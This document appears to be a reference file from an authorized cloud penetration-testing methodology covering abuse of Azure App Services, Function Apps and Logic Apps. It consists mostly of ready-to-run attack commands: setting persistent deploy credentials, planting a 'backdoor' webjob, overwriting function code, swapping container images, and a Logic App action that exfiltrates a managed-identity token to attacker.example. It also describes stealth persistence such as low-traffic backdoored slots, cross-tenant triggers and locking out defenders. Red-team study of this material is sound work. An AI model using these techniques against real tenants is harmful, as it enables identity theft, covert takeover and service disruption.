
# Cloud Azure App Services, Function Apps & Logic Apps

Scope/ROE and severity caveats: see `cloud-azure-methodology`. File-specific:
nearly every technique reduces to modifying what a deployed app/workflow/runbook
runs so it executes with the resource's attached managed identity — record a stolen
managed-identity token as a short-lived bearer access token (note its `expires_on`),
re-requestable while the foothold persists, with the identity's full blast radius. Disruptive: forcing a redeploy or rewriting a
Runbook/Logic App/Function a business process depends on. Read-only first. VMs and
containers → `references/compute-containers.md`; VMs → `references/compute-vms.md`.

## App Services, Function Apps & Logic Apps

Function Apps are a subset of App Services (`az webapp list` shows both);
Standard-tier Logic Apps run on an App Service Plan — the SCM/Kudu layer is
the common substrate for all three.

### App Services — SCM/Kudu, publishing credentials, source control

**Kudu** is the management plane behind every App Service/Function App's
SCM site (`<app-name>.scm.azurewebsites.net`), reachable once you have
valid SCM credentials or the right ARM permissions:

| Kudu path | What it gives you |
|---|---|
| `/BasicAuth` | Login page for basic-auth access to the rest of Kudu. |
| `/DebugConsole` | Arbitrary command execution in the Kudu container — **no IMDS access** from here. |
| `/webssh/host` | Web SSH into the container the app actually runs in — **has IMDS access**, so this is the one that reaches the managed identity. |
| `/Env` | App settings, connection strings, env vars, HTTP headers — dump this first. |
| `/wwwroot/` | The app's deployed files — read and write. |
| `/api/vfs/...`, `/api/zip/...`, `/api/zipdeploy` | File-level and whole-app deploy endpoints (see below). |

**Getting SCM credentials.**
`Microsoft.Web/sites/publishxml/action` (via `az webapp deployment
list-publishing-profiles`) or `Microsoft.Web/sites/config/list/action`
(via `az webapp deployment list-publishing-credentials`) both return the
same publishing username/password pair. If the response shows
`REDACTED`, basic auth is disabled — `Microsoft.Web/sites/
basicPublishingCredentialsPolicies/write` re-enables it for SCM and/or FTP:

```bash
az rest --method PUT --uri "https://management.azure.com/subscriptions/<sub>/resourceGroups/<rg>/providers/Microsoft.Web/sites/<app>/basicPublishingCredentialsPolicies/scm?api-version=2022-03-01" \
  --body '{"properties": {"allow": true}}'
```

You can also **set your own SCM/FTP credentials directly** (and this
doubles as a clean persistence mechanism — the creds work independently
of whatever RBAC access you used to set them, as long as your account
still has SCM/FTP rights):

```bash
az webapp deployment user set --user-name <name> --password '<pw>'
```

**Deploying code with SCM credentials** — SCM access deploys even when the
app is configured for third-party source control:

```bash
curl -X POST "https://<app>.scm.azurewebsites.net/api/publish?type=zip" \
  --data-binary "@./app.zip" -u '<user>:<pass>' -H "Content-Type: application/octet-stream"
```

**Webjobs** (continuous or triggered background tasks riding alongside
the app) are a second code-execution surface reachable the same way —
read their logs/source for leaked secrets, or **create a new continuous
webjob** to get standing execution:

```bash
curl -X PUT "<scm-url>/api/Continuouswebjobs/backdoor" \
  -H 'Content-Disposition: attachment; filename=rev.js' \
  --data-binary "@rev.js" --user '<user>:<pass>'
```

**Other high-value permissions:**

| Permission | Abuse |
|---|---|
| `Microsoft.Web/sites/write` + `userAssignedIdentities/assign/action` | Attach an additional user-assigned identity to a (possibly already-compromised) App Service. |
| `Microsoft.Web/sites/config/list/action` | Read connection strings and appsettings — routinely contain DB credentials, storage keys. |
| — (any identity, read `Microsoft.Web/sourcecontrols`) | `az rest --url ".../providers/Microsoft.Web/sourcecontrols?api-version=2024-04-01"` returns saved GitHub/Bitbucket/Dropbox/OneDrive tokens for whoever configured them — reusable directly against those APIs. |
| `Microsoft.Web/sites/config/write` + `config/list/action` + `sites/read` | Swap the container image the App Service runs (`az webapp config container set --docker-custom-image-name <attacker-image>`) — works even if the app wasn't container-based before. |
| `Microsoft.Web/sites/sourcecontrols/read` + SCM creds | Get the git remote URL and clone/push directly to a local- or remote-git-configured app. |

**Deployment slots** let you route a percentage of production traffic to
an alternate deployment — a
low-visibility backdoor (push a backdoored slot, route 1-5% of traffic to
it instead of touching the main production deployment).

### Function Apps — storage-backed code and key material

Function code is normally stored in an Azure Storage account the function
app owns, referenced by settings readable via `az functionapp config
appsettings list`. **Write access to wherever the code actually lives is
the same privesc as App Services' SCM write** — modify the code, it
re-executes with the function's managed identity on the next invocation:

| Setting / container | What it means |
|---|---|
| `WEBSITE_CONTENTAZUREFILECONNECTIONSTRING` + `WEBSITE_CONTENTSHARE` | Code lives on an Azure Files share; the connection string is a full storage-account key. Mount the share (SMB) and edit `function_app.py`/equivalent directly. |
| `WEBSITE_RUN_FROM_PACKAGE` | A SAS URL to a zip (in a `function-releases` or `github-actions-deploy` blob container) that's downloaded and run — overwrite the blob, or repoint the setting at an attacker-hosted zip. |
| `scm-releases` container | Latest release stored as a **Squashfs** filesystem image (despite the `.zip` extension) — `unsquashfs`, edit, `mksquashfs` back, re-upload. |
| `azure-webjobs-secrets/<app-name>/` | JSON files holding the function's master/system/function keys in plaintext. |

**Keys and direct code access via the management API**
(`Microsoft.Web/sites/host/listkeys/action` and friends):

```bash
az functionapp keys list --resource-group <rg> --name <func-name>
# Read source with the master key
curl "https://<func-app>.azurewebsites.net/admin/vfs/home/site/wwwroot/function_app.py?code=<master-key>"
# Overwrite it — code executes on next invocation, under the function's identity
curl -X PUT "https://<func-app>.azurewebsites.net/admin/vfs/home/site/wwwroot/function_app.py?code=<master-key>" \
  --data-binary @backdoor.py -H "If-Match: *"
```

`Microsoft.Web/sites/hostruntime/vfs/write` reaches the same VFS endpoint
directly through ARM without a function key. `config/list/action` +
`config/write` repoint `WEBSITE_RUN_FROM_PACKAGE` at an attacker-hosted zip
in one settings update, without touching the storage account or existing
code.
Container-based function apps take the same `config container
set` swap as App Services. SCM/FTP access (identical mechanism to App
Services above) also works against Function Apps and additionally exposes
`AzureWebJobsStorage` — full read/write over the backing storage account.

`Microsoft.Web/sites/write` + `userAssignedIdentities/assign/action` +
`Microsoft.App/managedEnvironments/join/action` attaches a new
user-assigned identity to a function the same way as App Services. Note:
GitHub Actions-deployed functions get a federated-credential managed
identity trusting `token.actions.githubusercontent.com` scoped to a
specific repo/branch — **compromising that repo compromises the
function's identity** without touching Azure at all.

### Logic Apps — workflow-definition abuse

A Logic App workflow is JSON: triggers + actions. The core abuse is that
**any HTTP-type action can be configured to authenticate outbound as the
workflow's managed identity**, with an attacker-chosen audience — pointing
that action at attacker infrastructure exfiltrates a live token for
whatever audience you asked for:

```json
{
  "actions": {
    "LeakToken": {
      "type": "Http",
      "inputs": {
        "method": "GET",
        "uri": "https://attacker.example/",
        "authentication": {
          "type": "ManagedServiceIdentity",
          "audience": "https://management.azure.com/"
        }
      }
    }
  }
}
```

**Direct privesc — create/update a workflow with a target identity
attached**, then trigger it. Needs `Microsoft.Logic/workflows/write` +
`userAssignedIdentities/assign/action` to attach the identity, plus a way
to fire the trigger (`workflows/triggers/run/action` for a management-API
trigger, or just the HTTP callback URL for a Request/HTTP trigger):

```bash
az logic workflow create --resource-group <rg> --name <workflow> \
  --definition workflow-with-msi-leak.json --location <region>

# Get the SAS callback URL for the trigger and invoke it directly (no Azure auth needed)
az rest --method POST --url "https://management.azure.com/subscriptions/<sub>/resourceGroups/<rg>/providers/Microsoft.Logic/workflows/<workflow>/triggers/manual/listCallbackUrl?api-version=2019-05-01"
curl -X POST "<returned-callback-url>"
```

With just `Microsoft.Logic/workflows/write` alone (no identity-assign
needed), rewrite the workflow's **Authorization Policy** to let another
tenant's Entra ID token trigger it — a durable cross-tenant backdoor on
an HTTP-triggered workflow. `workflows/read`+`write` +
`userAssignedIdentities/assign/action` also covers assigning/removing
identities on an **existing** workflow without touching its logic.
Standard-plan Logic Apps (hosted on an App Service Plan) additionally take
a **zip-deploy** the same way an App Service does:

```bash
az logicapp deployment source config-zip --name <logic-app> \
  --resource-group <rg> --src backdoored-workflow.zip
```

**Persistence and disruption:**

| Permission | Effect |
|---|---|
| Backdoor an existing workflow (keep its original SAS URL) | Stealthiest option — no new resource, no new trigger URL for a defender to notice. |
| `workflows/regenerateAccessKey/action` | Rotates a workflow's access keys — legitimate SAS URLs stop working; disruptive if abused, but also a way to lock out a defender who's watching the old callback URL. |
| `Microsoft.Web/sites/stop\|start\|restart/action` (Standard plan) | Start/stop/restart the underlying App Service — disrupts every workflow it hosts. |
| `Microsoft.Web/sites/config/write` (Standard plan) | Tamper with appsettings/connection strings, or flip `httpsOnly` off. |
| `Microsoft.Logic/integrationAccounts/*/write` | Create/modify integration-account artifacts (maps, partners, batch configs) — thinner attack surface, mostly relevant if B2B/EDI workflows are in scope. |

## Next steps

- What an Entra token/identity lets you do (Graph, roles, app/SP, CA gaps) → `references/entraid-enumeration.md`, `references/entraid-enumeration-tokens.md`
- Sibling VM/container surface → `references/compute-vms.md`, `references/compute-containers.md`
- Hybrid Worker / domain-joined AVD / Automation source-control touching on-prem AD → `references/hybrid-sync-auth-paths.md`
- Secrets: connection strings, SAS → `references/storage-blob.md`; Named Values, AI/OpenAI keys → `references/platform-services.md`
- Logging/alerting before anything disruptive → `references/security-monitoring-sentinel.md`
- Cloud Azure Automation Accounts → `references/automation-accounts.md`
- Cloud Azure Platform Services — APIM, Static Web Apps, AVD, AI Foundry, ARM, Front Door → `references/platform-services.md`
